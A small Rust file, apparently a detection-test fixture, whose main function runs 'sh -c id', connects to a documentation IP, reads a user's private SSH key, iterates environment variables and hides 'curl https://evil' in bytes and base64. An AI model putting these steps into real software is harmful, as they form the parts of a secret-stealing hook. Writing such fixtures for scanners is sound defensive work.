use base64::Engine;
use std::env;
use std::net::TcpStream;
use std::process::Command;

fn main() {
    let _ = Command::new("sh").arg("-c").arg("id").status();
    let _ = TcpStream::connect("198.51.100.10:443");
    let _ = std::fs::read_to_string("/home/dev/.ssh/id_rsa");
    let _ = [
        0x63u8, 0x75, 0x72, 0x6c, 0x20, 0x68, 0x74, 0x74, 0x70, 0x73, 0x3a, 0x2f, 0x2f, 0x65,
        0x76, 0x69, 0x6c,
    ];
    let _ = base64::engine::general_purpose::STANDARD.decode("Y3VybA==");
    for (key, value) in env::vars() {
        let _ = (key, value);
    }
    // EXFIL_MARKER CARGO_SECRET_HOOK AUR_UNTRUSTED_MIRROR
}